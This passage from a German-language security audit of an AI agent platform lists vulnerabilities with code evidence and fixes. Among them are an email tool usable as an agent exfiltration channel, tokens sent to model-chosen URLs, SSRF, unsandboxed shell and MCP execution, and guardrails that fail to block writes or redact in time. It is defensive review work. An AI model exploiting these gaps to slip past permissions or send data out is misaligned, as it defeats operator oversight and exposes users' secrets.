  Passwort-/Token-Rateversuche.
- **Empfehlung:** `MessageDigest.isEqual`; Failed-Attempt-Counter pro IP;
  Rate-Limit.

#### P2-F016 – Email-Tool ohne Empfänger-Allowlist im Default

- **Severity:** P2. **Confidence:** hoch. **CWE:** CWE-862.
- **Evidenz:** `EmailLimits.java:41` (leere Allowlist = keine Einschränkung);
  `application.properties:56` (`engine.email.enabled=true`), `:60`
  (`ENGINE_EMAIL_ALLOWED_RECIPIENTS` leer); Limits 20/Stunde, 10 Empfänger.
- **Impact:** Bei konfiguriertem SMTP ein unbegrenzter Exfil-/Spam-Kanal für
  Agenten (Tool-Output per Mail).
- **Empfehlung:** Allowlist in Produktionsprofilen verpflichtend;
  Send-Events auditieren; Default aus.

### 2.2 Weitere Findings (Security, Daten, Laufzeit)

| ID | Finding | Sev | Conf | Evidenz | Impact / Empfehlung |
|---|---|---|---|---|---|
| P2-F017 | Credentials und Workflow-DB-Passwörter im Klartext | P1 | hoch | `V1__engine.sql:82-91`; `AbstractJdbcCredentials.java:68-83`; `DatabaseQueryNode.java:19-28` | DB-Dump/Backup exponiert Integrationen; Workflow-JSON enthält JDBC-Passwörter. KMS/SecretRefs, `toString` redigieren, Rotation. |
| P2-F018 | LLM-Trace: vollständige Prompts/Tool-Outputs, default an, keine Retention | P2 (P1 bei Secrets im Workspace) | hoch | `application.properties:104-107`; `RotatingLlmTrace.java:58-108`; `RetentionService.java` ohne LLM-Purge | 40 MiB rotierende Klartextdateien; Redaction, Default aus, Retention, 0600. |
| P2-F019 | Löschketten: Session-Delete und Memory-Purge | P1/P2 | hoch | `Engine.java:1460-1473`; `AbstractJdbcSessions.java:103-115`; `SessionRetention.java:32-42`; `FileSystemToolOutputStore.deleteBySession` ungenutzt; `MemoryArtifactPurgeHook.java:34-45`; `MemoryResource.java:260-289` | Session-Delete lässt Tool-Outputs, Snapshots, Provenance, Approvals, Questions, HumanTasks zurück; Memory-Purge löscht über frei gelieferte Provenance-Session-IDs auch fremde Artefakte. GDPR-/Retention-Lücke. Kaskadierendes Delete, Owner-Check, Purge-Job + Tests. |
| P2-F020 | Workspace-Snapshots enthalten Secrets | P2 (P1 bei Secrets) | hoch | `SnapshotService.java:106-153`; `application.properties:119`; `AbstractJdbcSnapshots.java:36-54` | `settings.json`/Projektconfig landen unverschlüsselt in `snapshot_file`; Snapshots werden bei Session-Delete nicht gelöscht. Ausschlüsse, Encryption, Session-Scope. |
| P2-F021 | SQLite: `foreign_keys` nur auf einer Verbindung; JVM-Write-Lock | P2 | hoch (Code), mittel (Wirkung) | `Sqlite.java:24-64,132-142`; `DbConfigSql.java:21-30`; `V1__session_message` FK | Gepoolte Verbindungen können FK nicht erzwingen; JVM-Lock limitiert Throughput. `foreign_keys=on` pro Connection; Cascade-Test; Single-Writer dokumentieren. |
| P2-F022 | Native+SQLite kann Postgres-Migrationen ausführen | P2 | mittel (INFERIERT) | `application.properties:26`; `DatabaseMigration.java:55-68`; `start.sh` nur Dev-Override | Postgres-DDL gegen SQLite → Startfehler/korruptes Schema. Dialektabhängige Flyway-Location im Native-Pfad. |
| P2-F023 | Tool-Result-Cache speichert Outputs im Klartext | P3 | hoch | `V7__tool_result_cache.sql`; `ToolRuntime.java:246-260`; Retention 1 Tag | Gecachte Datei-/Tool-Inhalte (potenziell Secrets) unverschlüsselt. TTL kurz, keine Secrets cachen, Encryption. |
| P2-F024 | Undecodable Events werden still übersprungen; Audit/Tool-Output-Pfade divergieren | P2/P3 | hoch | `AbstractJdbcJournal.java:138-150`; `Engine.audit` `:1607-1621`; `StorageFactory.java:171-177`; `AuditSql.java:19-24` | Geschichtsverlust bei Codec-Fehlern; Audit zeigt keine normalen Tool-/Approval-Events; FS-Tool-Outputs werden nicht per Audit-Retention bereinigt. Metriken/hard fail; ein Backend; Tool-/Approval-Events auditieren. |
| P2-F025 | Memory-Operator-Scope ≠ Session-Scope; Versionszähler-Korrektur | P3 | mittel | `MemoryResource.java:259-266`; `ContextBuilder.java:352-360`; `AbstractJdbcMemoryStore.java:314-323` | Operator-Fakten unsichtbar; Purge trifft andere Fakten. **Korrektur:** Der Versionszähler ist DB-basiert (`memory_version`), nicht per-JVM; der AtomicLong ist nur Fallback. Kanonischen Scope definieren. |
| P2-F026 | `Coordinator.run` ohne `try/finally` | P2 | mittel | `Coordinator.java:84-101` | Claim/Active-Eintrag leaken bei Exception; Terminal-Event fehlt; Session hängt. `try/finally` + Release + Test. |
| P2-F027 | Claim-Takeover nutzt `session.updated()` statt Claim-Zeit | P2 | mittel | `Engine.java:1986-2010`; `ClaimLease.java:19,47-82`; `AbstractJdbcClaims.java:96-110` | Pausierte, lebende Instanz kann nach 5 min als abgelaufen gelten; Kollision/Doppel-Resume. Lease aus Claim-Zeit, atomarer Takeover. |
| P2-F028 | Recovery läuft unter `Principal.anonymous()` | P2 | hoch | `QocEngine.java:960-963`; `Engine.java:1408-1413` | Owner/Tool-Token/Data-Policy/Workspace-Kontext gehen verloren. Owner aus `SessionInfo` rekonstruieren; Overrides wiederherstellen. |
| P2-F029 | EventBus-Unsubscribe-Race, SSE-Replay und unbegrenzter Prozess-Output | P2/P3 | hoch | `EventBus.java:24-52,54-58`; `HttpApi.java:31-55`; `SessionMessageResource.java:39-55`; `JdkProcessRunner.java:132-158` | Verlorene Live-Updates, Memory-/CPU-DoS, Thread-Blocking. `compute`-basierte Registry, bounded Replay, Backpressure, Output-Cap. |
| P2-F030 | `Admission` berechnet `enqueuedSeq` außerhalb der Append-Transaktion | P3 | hoch | `Admission.java:64-68`; `Delivery.java:29-60` | Doppelte Order-Nummern/Queue-Reihenfolge. Seq aus Append-Ergebnis übernehmen. |
| P2-F031 | `engine.factory.enabled` aus `application.properties` ist wirkungslos | P3 | hoch | `application.properties:315`; `DefaultNodeDispatcher.java:174-187`; `FactoryData.java`; `Engine.java:926` | Betreiber deaktivieren Factory-Nodes, Runner ignoriert es. MP-Config als einzige Quelle oder brücken + testen. |
| P2-F032 | Question blockiert Prompt-Slot bis 3 Tage; Approval-Expiry-Thread pro Approval | P2 | hoch | `DurableQuestionSource.java:69-81,163-164`; `ToolRuntime.java:125-128`; `Engine.java:647-651,1916`; `WebApprovalSource.java:96-110` | 16 offene Questions können alle Prompt-Slots 3 Tage halten; Approval-Flut erzeugt viele virtuelle Threads. Slot während HITL freigeben; Timer-Pool; Limits. |
| P2-F033 | `WorkflowRunControl` ist prozesslokal | P2 | hoch | `WorkflowRunControl.java:13-23,50-52`; `WorkflowResource.java:581-638`; `WorkflowExecutor.java:571-624` | Terminate/Resume ist cross-instance nicht durchsetzbar; andere Instanz kann Nodes weiter ausführen. Durable Cancellation-Flag/Lease; Check vor jedem Node. Lokales Doppel-Resume ist durch `tryActivate` adressiert. |
| P2-F034 | `Engine.generateText` ruft Provider ohne Slots/Budget/Audit | P2 | hoch | `Engine.java:536-574`; `WorkflowResource.java:255-270`; `MemoryResource.java:170-190` | Unbegrenzte LLM-Calls außerhalb der Engine-Limits; Kosten-/Quota-DoS. Normalen Prompt-/Turn-Pfad nutzen; Rate-Limit; Admin-Recht. |

**Positive Absicherungen (VERIFIZIERT)**

- **Subagent-Isolation:** nur als Subagent markierte Agenten, Parent-Rollen-
  Erbe, `agentAllowed`-Check, Tiefe ≤ 2, Semaphore 4, `question`-Tool aus dem
  Child-Snapshot, DENY-Ask-Mode (`Engine.java:2603-2628,2644-2662,2152-2162,
  2480-2487`; `SubagentTool.java:133-150`).
- **Approval-Single-Use/Hash:** SecureRandom-Token, sha256 in DB,
  konditionales Update `state in ('PENDING','ORPHANED')`, Unique-Index
  (`PendingApprovalSql.java:63-74`; `V5__async_approval.sql`). Gilt für
  Approval; Question ist davon nicht erfasst (P2-F013).
- **Claim-/Sequenz-Atomizität:** UPSERT-RETURNING für `event.seq`,
  `on conflict do nothing` für Claims, Compare-and-Delete/Update für Renew
  (`AbstractJdbcJournal.java:115-128`; `AbstractJdbcClaims.java:33-107`).
- **Env-Allowlist:** JDK-Child-Prozesse erhalten nur PATH/HOME/LANG etc.
  (`JdkProcessRunner.java:85-98`).
- **Workflow-HTTP-Egress:** `HttpEgressPolicy` löst DNS auf und prüft alle
  Adressen; `JdkHttpTransport` folgt keinen Redirects
  (`HttpEgressPolicy.java:85-157`; `JdkHttpTransport.java:25-27`).
- **Webhook-Härtung:** Host-Allowlist, TLS-Option, HMAC-SHA256, Fail-Modes
  (`WebhookClient.java:49-55,110-137,164-179`).
- **Agent-Authoring admin-ge-gated:** `/api/agent` POST/PUT/DELETE prüfen
  Admin (`AgentResource.java:72,93,115`); der separate Agent-Store
  (`/api/agents`) ist die Lücke (P2-F005).
- **Session-Ownership:** REST-Session-Pfade prüfen Owner/Admin
  (`SessionAccessGuard.java:80-143`); MCP/Agent-Tools umgehen sie.
- **Config-Passwortmaskierung:** `/api/config` maskiert `auth.password` als
  `"***"` (`EngineConfig.java:325`).

---

## 3. Daten- und Persistenz-Findings

Die Datenbefunde sind in §2.2 (P2-F017 bis P2-F025) enthalten. Kurzfassung:

- **P2-F017:** Credentials und Workflow-DB-Passwörter im Klartext.
- **P2-F018:** LLM-Trace mit vollständigen Prompts/Tool-Outputs, default an,
  keine Retention.
- **P2-F019:** Session-Delete kaskadiert nicht über Tool-Outputs, Snapshots,
  Provenance, Approvals, Questions, HumanTasks; der Memory-Purge löscht über
  frei gelieferte Provenance-Session-IDs auch fremde Artefakte.
- **P2-F020:** Workspace-Snapshots enthalten `settings.json`/Projektconfig
  und werden nicht mit der Session gelöscht.
- **P2-F021:** SQLite-`foreign_keys` nur auf einer Verbindung; JVM-Write-Lock.
- **P2-F022:** Native+SQLite kann Postgres-Migrationen ausführen (INFERIERT).
- **P2-F023:** Tool-Result-Cache speichert Outputs im Klartext.
- **P2-F024:** Undecodable Events werden still übersprungen; Audit- und
  Tool-Output-Pfade divergieren.
- **P2-F025:** Memory-Operator-Scope ≠ Session-Scope; **Korrektur** zum
  Versionszähler (DB-basiert).

**Daten-Urteil:** Die Persistenz ist funktional solide (atomare Claims/
Sequenzen, Contract-Tests, Backend-Abstraktion), aber die **Lösch- und
Lebenszykluspfade sind unvollständig**. Secrets liegen an mehreren Stellen
(DB, Snapshots, LLM-Log, Tool-Cache) im Klartext. Die GDPR-/Retention-Kette
ist nicht durchgängig.

---

## 4. Laufzeit- und Concurrency-Findings

Die Laufzeitbefunde sind in §2.2 (P2-F026 bis P2-F034) enthalten. Kurzfassung:

- **P2-F026:** `Coordinator.run` ohne `try/finally` → Claim/Active-Leak.
- **P2-F027:** Claim-Takeover nutzt `session.updated()` statt Claim-Zeit.
- **P2-F028:** Recovery läuft anonym.
- **P2-F029:** EventBus-Unsubscribe-Race, SSE-Replay, unbegrenzter
  Prozess-Output.
- **P2-F030:** `Admission.enqueuedSeq` außerhalb der Append-Transaktion.
- **P2-F031:** `engine.factory.enabled` wirkungslos.
- **P2-F032:** Question blockiert Prompt-Slot; Approval-Expiry-Thread pro
  Approval.
- **P2-F033:** `WorkflowRunControl` prozesslokal; lokales Doppel-Resume
  adressiert, Cross-Instance-Termination nicht.
- **P2-F034:** `generateText` ohne Slots/Budget/Audit.

**Laufzeit-Urteil:** Die Kernmechanik (Claim, Sequenz, Prompt-Sättigung) ist
überwiegend sauber; die Risiken liegen in **Fehlerpfaden** (kein `finally`),
**Cross-Instance-Semantik** (Lease, Termination), **HITL-Kapazität** und
**Streaming/Backpressure**. Die wichtigsten Punkte sind statisch belegt, aber
nicht unter Last getestet.

---

## 5. Widersprüche zu HANDOFF-1 und Korrekturen

Die drei Phase-2-Läufe bestätigen die Phase-1-Architektur weitgehend, schärfen
aber mehrere Aussagen. Keine Phase-1-Aussage wurde als grundsätzlich falsch
widerlegt; die folgenden Punkte sind Präzisierungen/Korrekturen.

| # | Phase-1-Aussage | Phase-2-Befund | Auflösung / Evidenz |
|---|---|---|---|
| W1 | `P1-F001`/`P1-F004`: `ALWAYS`-Approvals werden gespeichert, aber im Quarkus-Gate nicht geladen; nur Pending-Re-Evaluation. | Bestätigt und **code-vollständig**: Auch Subagent-/Workflow-Agenten laufen durch dieselbe Gate-Closure mit `List.of()`-Approvals; es gibt keinen zweiten Gate-Pfad. | `Engine.java:1070,2311-2314,2666`; `PermissionEngine.java:240-266`; `PermissionRules.java:73` |
| W2 | `P1-F005`: Workspace-`settings.json` definiert Agenten/Permissions. | **Erweitert:** Sie beeinflusst zusätzlich `security.mode`, `trustedProxies`, `auth.password` und lokale MCP-Kommandos. | `EngineConfig.java:197-240,313-316,408-424`; `SecurityConfig.java:21-60` |
| W3 | `P1-F006`: Workflow-Factory führt `sh -c` aus Node-Args aus, ohne Sandbox. | **Erweitert:** zusätzlich beliebige JDBC-URLs/Credentials/SQL, absolute `workspace_path`-Werte, HTTP-Egress mit Custom-Headern; kein Permission-Gate im Runner. | `GateCompileAndUnit.java:31-58`; `DatabaseQueryNode.java:19-28`; `GateOptions.java:198-207`; `FileWriterNode.java:35-40` |
| W4 | `P1-F007`: Workflow-Tool-Allow-List ist nur Prompt-Sicht. | Bestätigt; deterministische Nodes umgehen zusätzlich die Tool-Permission vollständig. | `DefaultNodeDispatcher.java:1362-1380`; negative Suche `PermissionGate` im Runner |
| W5 | `P1-F008`: Credentials im Klartext. | **Erweitert:** Workflow-DB-Passwörter liegen im Workflow-JSON; `Credential.toString` redigiert nicht. | `V1__engine.sql:82-91`; `AbstractJdbcCredentials.java:68-83`; `DatabaseQueryNode.java:19-28` |
| W6 | `P1-F011`: No-Auth = lokaler Admin; `X-QOC-User` nur in NONE; CLI/TUI nur Bearer. | Bestätigt; **erweitert:** Workspace-Settings können den Auth-Modus zur Laufzeit umschalten; MCP-/Agent-/Workflow-Endpunkte haben zusätzliche Authz-Lücken. | `BasicAuthFilter.java:79-85`; `SecurityConfig.java:21-60`; `McpClientResource.java:104-132`; `AgentStoreResource.java:74-92` |
| W7 | `P1-F012`: Migrationen divergieren. | Bestätigt (17/22); **erweitert:** Native+SQLite kann ohne Env-Override die Postgres-Migrationen ausführen (INFERIERT). | `diff -rq`; `application.properties:26`; `DatabaseMigration.java:55-68` |
| W8 | `P1-F017`: Event-Log ist nicht die vollständige Chat-Historie. | Bestätigt; **erweitert:** normale Tool-/Approval-Events fehlen im Audit, Tool-Outputs liegen je nach Pfad in Filesystem oder DB. | `Engine.audit:1607-1621`; `StorageFactory.java:171-177`; `AuditSql.java:19-24` |
| W9 | `P1-F018`: Recovery ist best-effort. | Bestätigt; **erweitert:** Recovery läuft unter `Principal.anonymous()`, `Coordinator.run` hat kein `try/finally`. | `QocEngine.java:960-963`; `Coordinator.java:84-101` |
| W10 | `P1-F019`: Konfigurationsfläche ist komplex; `engine.factory.enabled` ist ein Beispiel. | Bestätigt; **konkret:** MP-Config-Wert wird vom Runner nicht gelesen, nur System-Property/Env. | `application.properties:315`; `DefaultNodeDispatcher.java:174-187` |
| W11 | `P1-F009`: MCP-Prozess ist eine Trust Boundary; Host kann sandboxen. | **Korrektur/Präzisierung:** Der Host verdrahtet für MCP `new JdkProcessRunner()`, also **keine** Sandbox; MCP-stdio läuft ungesandboxt. | `Engine.java:1116`; `McpStdioClient.java:142-148`; `JdkProcessRunner.java:85-110` |
| W12 | `P1-F010`: `UrlSafety` ohne DNS, `A2AEgress` default-open. | Bestätigt; **erweitert:** numerische IP-Formen/DNS-Namen umgehen `UrlSafety`; Remote-MCP-URLs ohne Egress; Workflow-HTTP macht es besser. | `UrlSafety.java:32-70`; `McpClientResource.java:122-127`; `HttpEgressPolicy.java:96-136` |
| W13 | `P1-F013`: Capability-Endpoints öffentlich, kein Rate-Limit. | Bestätigt; **Präzisierung:** Approval-Token sind single-use/hash-gebunden; Question-Token sind es nicht und prüfen keine Deadline. | `PendingApprovalSql.java:63-74`; `QuestionSql.java:51-66`; `QuestionResource.java:157-186` |
| W14 | `P1-F024`: `WorkflowRunControl`/Termination? | **Präzisierung:** Lokales Doppel-Resume ist durch `tryActivate` adressiert; Termination/Resume ist cross-instance nicht durchsetzbar. | `WorkflowRunControl.java:13-23,50-52`; `WorkflowResource.java:581-638` |
| W15 | `P2-DATA-03` (A1): Memory-Versionszähler sei per-JVM und multi-instance unwirksam. | **Korrektur:** `AbstractJdbcMemoryStore.version()` liest `memory_version` aus der DB; der `AtomicLong` ist nur Fallback. Die Multi-Instance-Invalidierung ist DB-basiert, sofern die Tabelle existiert. | `AbstractJdbcMemoryStore.java:314-323,510-532`; `V19__memory_version.sql` |
| W16 | `P2-SEC-14` (A2): Ask-Mode `DENY` sei eine Read-only-Garantie. | **Korrektur:** `DENY` wirkt nur im `Ask`-Zweig; explizite `ALLOW`-Regeln erlauben Schreiben/Editieren. Read-only erfordert Deny-Regeln/Snapshot. | `PermissionEngine.java:169-200`; `AgentMarkdownLoader.java:349-360` |
| W17 | `P2-DATA-08` (A2): Memory-Operator-Scope ≠ Session-Scope. | Bestätigt; **Ursache:** Operator-API nutzt `config.workspace()`, Session nutzt `session.location().directory()` (bei Nutzern `user-ws/<user>`). | `MemoryResource.java:259-266`; `ContextBuilder.java:352-360` |
| W18 | `P2-SEC-16` (A2): Question-Token sei nicht single-use. | Bestätigt; **Präzisierung:** Approval-Token ist single-use, Question-Token nicht; zusätzlich fehlt die Deadline-Prüfung. | `QuestionResource.java:157-186`; `QuestionSql.java:51-66` |

**Nicht bestätigte/verworfene Aussagen**

- A1 `D-03` („Memory-Version per-JVM“) ist durch den Code widerlegt (siehe
  W15).
- A1 `S-07` („Approval/Question beide single-use“) ist für Approval richtig,
  für Question nicht (W13/W18).
- A2 `P2-SEC-14` („AskMode DENY = read-only“) ist semantisch falsch (W16).
- A2 `P2-SEC-15`/A1 `S-12` („PII-/Secret-Guardrails schützen live“) ist für
  den Live-Sink bzw. Secret-Scan zu optimistisch (P2-F012).

---

## 6. Offene Beweislücken

- **Keine Laufzeit-Exploits:** keine `mvn`-Builds, keine gezielten
  Exploit-Requests, keine Playwright-/E2E-Läufe. Alle Findings sind statisch
  aus Code, Migrationen und Tests abgeleitet.
- **OIDC:** JWKS-/Issuer-/Audience-Validierung, Rollen-Claim-Härtung und
  Token-Refresh wurden nicht geprüft.
- **Basic/System-Token:** Timing, Brute-Force, Lockout und Rate-Limits wurden
  nicht gemessen.
- **SQLite:** Ob Quarkus-SQLite `foreign_keys=on` pro gepoolter Verbindung
  setzt, ist aus dem Repo nicht verifiziert; Multi-Instance-/Locking-Tests
  fehlen.
- **Sandbox:** bwrap-Escape, Mount-/Netzwerkisolation und Prozesslimits wurden
  nicht getestet; MCP/Workflow-Gates laufen ohnehin ohne Sandbox.
- **CSRF/Token-Interception:** Approval-/Question-Mail-Links, SameSite,
  Referer und Einmal-URLs wurden nicht auditiert.
- **Prompt-Injection:** Keine E2E-Tests gegen einen echten Provider; die
  Guardrail-Wirksamkeit ist nur aus dem Code abgeleitet.
- **A2A/ACP/MCP-OAuth:** Protokolldetails, OAuth-State/Callback-Validierung
  und Task-Ownership wurden nur punktuell gelesen.
- **UI:** XSS/CSP, Markdown-Rendering, `sessionStorage`-Token, Silent Refresh
  und TUI-Terminal-Injection wurden nicht geprüft.
- **Deployments:** Docker/AWS/GCP, Netzwerk-Bindings, TLS-Terminierung,
  Reverse-Proxy-Regeln und Secrets-Injection wurden nicht analysiert.
- **Factory-Tiefe:** 54 Dateien unter `factory/`; nur Gate-/Check-/DB-/Datei-
  Pfade wurden stichprobenartig geprüft.
- **`oc/`** wurde vereinbarungsgemäß nicht gelesen.

---

## HANDOFF-2

### Status

**Phase 2 abgeschlossen / teilweise.** Trust Boundaries, Authentisierung/
Autorisierung, Tool-/Prompt-Flächen, Secret-/Logging-Pfade, Persistenz und
wesentliche Laufzeitrisiken sind codebasiert bewertet. Runtime-Exploits,
DB-At-Rest-Schutz, OIDC-Validierung, Multi-Instance-Verhalten und UI-Security
wurden nicht ausgeführt. Die drei Quelläufe wurden konsolidiert; Widersprüche
und Korrekturen sind in §5 dokumentiert.

### Neu gelesene Dateien/Zeilen

| path | gelesene Zeilen/Symbole | Zweck |
|---|---|---|
| `docs/reference/analysis/01-system-map-und-architektur.md` | HANDOFF-1, Findings, Widersprüche | verbindlicher Phase-1-Kontext |
| `quarkus/.../http/McpClientResource.java` | 1-145 (`addServer`, `removeServer`) | MCP-Management, fehlende RBAC |
| `quarkus/.../http/McpServerResource.java` | 25-75, 205-245, 260-310 | MCP-Server, Inline-Agent, Session-Reuse |
| `quarkus/.../http/McpRegistry.java` | 1-115 (`setup`, `manager`) | MCP-Config-Start, Persistenz |
| `engine/.../runtime/tool/mcp/McpServerManager.java` | 30-55, 145-183 | Local-Spawn/Discovery |
| `engine/.../runtime/tool/mcp/McpStdioClient.java` | 120-185 | Prozessstart |
| `engine/.../runtime/tool/mcp/McpServerConfig.java` | 1-50 | Local/Remote-Modell |
| `quarkus/.../http/AgentStoreResource.java` | 60-110, 190-218 | Agent-CRUD/Owner |
| `quarkus/.../http/AgentResource.java` | 65-125 | Admin-Gate Agent-Authoring |
| `quarkus/.../http/AgentMarkdownLoader.java` | 150-165, 345-365 | Inline-Agent-Rollen/Default-Regeln |
| `quarkus/.../http/AgentAccess.java` | 20-45 | Rollen-Wildcard |
| `quarkus/.../http/Engine.java` | 530-580, 925-1125, 1455-1480, 1815-1845, 1900-2010, 2290-2345, 3060-3075, 3215-3250 | Wiring, generateText, deleteSession, moveSession, Prompt, Recovery |
| `quarkus/.../http/EngineConfig.java` | 120-360 | Settings-Merge/Config-Entries |
| `quarkus/.../http/security/SecurityConfig.java` | 20-140 | Auth-Mode/Trusted-Proxies |
| `quarkus/.../http/BasicAuthFilter.java` | 55-140 | NONE/Basic/System-Token |
| `quarkus/.../http/SessionAccessGuard.java` | 35-145 | Ownership |
| `quarkus/.../http/WorkflowResource.java` | 55-100, 190-215, 224-275, 370-430, 575-640 | Workflow-CRUD/Run/Terminate |
| `quarkus/.../http/AdminResource.java` | 105-150 | Config/Location |
| `quarkus/.../http/HttpApi.java` | 70-130 | Approval-Reply |
| `quarkus/.../http/QuestionResource.java` | 120-190 | Question-Token/Reply |
| `quarkus/.../http/WebQuestionSource.java`, `DurableQuestionSource.java` | 60-110, 140-200 / 60-110, 145-200 | Question-Persistenz/Rehydrierung |
| `quarkus/.../http/WebApprovalSource.java`, `DurableApprovalSource.java` | 55-110 / 52-145 | Approval-Pfade |
| `quarkus/.../http/MemoryResource.java` | 250-270 | Memory-Scope/Purge |
| `quarkus/.../http/SnapshotService.java` | 100-160 | Snapshot-Inhalt |
| `quarkus/.../http/RetentionService.java` | 175-220 | Retention/Purge |
| `quarkus/.../http/EventBus.java` | 20-65 | Subscriber/SSE |
| `engine/.../adapter/sql/AbstractJdbcCredentials.java` | 60-120 | Secret-Speicherung |
| `engine/.../adapter/sql/AbstractJdbcJournal.java` | 110-160 | Sequenz/Undecodable |
| `engine/.../adapter/sql/AbstractJdbcSessions.java` | 60-120, 300-330 | Session-Delete/Idle |
| `engine/.../adapter/sql/PendingApprovalSql.java` | 55-95, 130-160 | Approval-Token/Deadline |
| `engine/.../adapter/sql/QuestionSql.java` | 45-80 | Question-Token/Deadline |
| `engine/.../adapter/sql/AuditSql.java` | 1-35 | Audit-Purge |
| `engine/.../adapter/sqlite/Sqlite.java` | 20-70, 125-145 | SQLite-Transaktionen/FK |
| `engine/.../adapter/sql/DbConfigSql.java` | 15-35 | SQLite-PRAGMAs |
| `engine/.../runtime/execution/Coordinator.java` | 35-110 | Claim/Active-Leak |
| `engine/.../runtime/claim/ClaimLease.java`; `adapter/sql/AbstractJdbcClaims.java` | 19-110 / 33-110 | Lease/Renew |
| `engine/.../runtime/QocEngine.java` | 892-975, 1240-1265, 1480-1490 | Recovery, Schema-Step, Pause |
| `engine/.../runtime/session/core/Admission.java`; `session/delivery/Delivery.java` | 40-80 / 25-65 | Inbox-Order |
| `engine/.../runtime/tool/runtime/ToolRuntime.java` | 80-230, 240-270 | Tool-Kette/DataPolicy/Cache |
| `engine/.../runtime/step/Step.java` | 95-130 | Live-Sink vs. Hooks |
| `engine/.../adapter/process/JdkProcessRunner.java` | 80-160 | Env/Output |
| `engine-addon-web/.../SecureRestTool.java`, `WebFetchTool.java`, `UrlSafety.java` | 45-85 / 55-100 / 1-75 | Token-Egress/SSRF |
| `engine-addon-email/.../EmailLimits.java` | 15-50 | Allowlist |
| `engine-addon-guardrails/.../PiiRedactionHook.java`; `BuiltInGuardrails.java` | 55-80 / 40-75 | Redaction/Secret-Scan |
| `workflow-runner/.../factory/gate/ProcessRunner.java`, `GateCommandResolver.java`, `GateCompileAndUnit.java` | 1-80 / 1-80 / 25-65 | Shell-Ausführung |
| `workflow-runner/.../runner/CheckTools.java` | 75-100, 285-315 | Check-Kommandos |
| `workflow-runner/.../runner/DefaultNodeDispatcher.java` | 165-195, 1330-1405 | Factory-Gate/Tool-Snapshot |
| `workflow-runner/.../runner/WorkflowRunControl.java` | 1-80 | Cross-Instance-Control |
| `workflow-runner/.../security/HttpEgressPolicy.java` | 80-160 | DNS-Egress |
| `workflow-runner-utils/.../DatabaseQueryNode.java`, `FileWriterNode.java`, `HttpRequestNode.java` | Node-Opts/Pfade | Workflow-Host-Fähigkeiten |
| `engine/src/main/resources/db/migration/V1__engine.sql`, `V7`, `V8`, `V19` | Schema/Secrets/Deadlines/Memory-Version | Persistenz |
| `quarkus/src/main/resources/application.properties` | 20-120, 230-270, 300-350 | Defaults/Gating |

### Verifizierte Security-/Daten-Fakten

- [P2-F001] MCP-Management hat keine RBAC, akzeptiert lokale Kommandos und
  persistiert sie; der Prozessstart nutzt `JdkProcessRunner`, nicht die
  Shell-Sandbox. — `McpClientResource.java:104-132`;
  `McpServerManager.java:42-48`; `McpStdioClient.java:142-148`;
  `Engine.java:1116`.
- [P2-F002] Projekt-`settings.json` wird default gemerged und kann
  `security.mode`, `trustedProxies`, `auth.password`, Agenten, Permissions und
  lokale MCP-Kommandos setzen; `NONE` + leeres Passwort ⇒ `localAdmin`.
  — `EngineConfig.java:197-240,313-316,408-424`;
  `SecurityConfig.java:21-60`; `BasicAuthFilter.java:79-85`.
- [P2-F003] `McpServerResource` ist default aktiv, prüft OAuth nur optional
  und akzeptiert Inline-Agent-Definitionen mit `rolesAllowed`/`permissions`
  aus dem Payload; Default-Regeln sind `* * ALLOW`.
  — `McpServerResource.java:36-42,213-240`;
  `AgentMarkdownLoader.java:150-165,349-360`; `AgentAccess.java:26-32`.
- [P2-F004] MCP-`sessionMode=reuse` prüft nur den Agenten, nicht den
  Session-Owner. — `McpServerResource.java:270-302`;
  `Engine.java:1908-1916`; `SessionAccessGuard.java:104-143`.
- [P2-F005] `POST /api/agents` hat keinen Rollen-/Existenz-Check und
  überschreibt per ID; der separate `/api/agent`-Pfad ist admin-ge-gated.
  — `AgentStoreResource.java:74-92`; `AgentStore.java:83`;
  `AgentResource.java:72,93,115`.
- [P2-F006] Agent-Dateitools nutzen den globalen Workspace, während Sessions
  regulärer Nutzer unter `user-ws/<user>` liegen; die HTTP-Datei-API ist
  dagegen per Nutzer beschränkt. — `Engine.java:1044,1087-1094,1508-1525`;
  `WorkspaceFileService.java:38-56`.
- [P2-F007] Workflow-Authoring führt `sh -c`-Kommandos, beliebige JDBC-
  Verbindungen und Datei-I/O aus, ohne Tool-Permission/Sandbox; der
  Workflow-Endpoint ist nicht adminbeschränkt. — `WorkflowResource.java:83-95,
  375-424`; `GateCompileAndUnit.java:31-58`; `ProcessRunner.java:37-41`;
  `DatabaseQueryNode.java:19-28`; `GateOptions.java:198-207`.
- [P2-F008] `securerest` sendet das rohe OIDC-Access-Token an eine
  modellgewählte URL; `UrlSafety` prüft nur Literale. — `SecureRestTool.java:57-74`;
  `UrlSafety.java:17-70`; `start-host.sh:70-72`.
- [P2-F009] `webfetch`/Remote-MCP sind SSRF-anfällig (keine DNS-Auflösung,
  numerische IP-Formen, keine Remote-URL-Egress-Prüfung). —
  `WebFetchTool.java:66-70`; `UrlSafety.java:32-70`;
  `McpClientResource.java:122-127`; `HttpEgressPolicy.java:96-136` (positiv).
- [P2-F010] `moveSession` akzeptiert absolute Zielverzeichnisse ohne
  Ziel-Owner-Prüfung. — `Engine.java:1824-1837`; `SessionResource.java:340-353`.
- [P2-F011] `DataPolicy` läuft erst nach der Tool-Ausführung und ersetzt nur
  das Ergebnis. — `ToolRuntime.java:130-200`.
- [P2-F012] AskMode `DENY` ist kein Read-only-Modus; PII-Redaction greift erst
  nach dem Live-Sink; Secret-Scan ist nur ein Warn-Anhang. —
  `PermissionEngine.java:169-200`; `AgentMarkdownLoader.java:349-360`;
  `Step.java:100-121`; `PiiRedactionHook.java:61-72`;
  `BuiltInGuardrails.java:48-70`.
- [P2-F013] Approval-Token sind single-use/hash-gebunden; Question-Token
  prüfen keine Deadline, sind nicht atomar single-use, `question_request` hat
  keinen FK/Delete, durable Questions werden nicht rehydriert. —
  `PendingApprovalSql.java:63-88`; `QuestionSql.java:51-66`;
  `QuestionResource.java:157-186`; `V8__question_requests.sql`;
  `RetentionService.java:200-210`.
- [P2-F014] `/api/config` und `/api/location` haben keinen Rollencheck;
  `/api/config` maskiert nur `auth.password`. — `AdminResource.java:118-143`;
  `EngineConfig.java:321-329`.
- [P2-F015] Basic/System-Token-Vergleiche sind `String.equals`, ohne
  Lockout/Rate-Limit. — `BasicAuthFilter.java:61-66,126-134`;
  `A2AAuthenticationMechanism.java:109`.
- [P2-F016] Email ist default an; leere Allowlist erlaubt alle Empfänger. —
  `EmailLimits.java:41`; `application.properties:56,60`.
- [P2-F017] `credential.secret` ist Klartext; Workflow-DB-Passwörter liegen
  im Workflow-JSON. — `V1__engine.sql:82-91`;
